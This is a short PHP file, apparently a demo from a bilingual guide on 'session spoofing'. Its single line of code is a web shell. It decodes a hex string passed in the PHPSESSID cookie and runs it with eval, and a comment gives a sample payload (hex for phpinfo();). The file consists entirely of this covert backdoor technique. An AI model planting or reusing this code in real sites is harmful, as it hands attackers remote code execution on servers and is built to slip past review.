<?php
// Demo for Guide 13.6 Session Spoofing | 手册 13.6 Session伪造传参
// 通过伪造的 SessionID 传递 Hex 编码的 Payload
// 用法 Usage: Cookie: PHPSESSID=706870696e666f28293b （即 phpinfo(); 的Hex编码）
eval(hex2bin(session_id(session_start())));
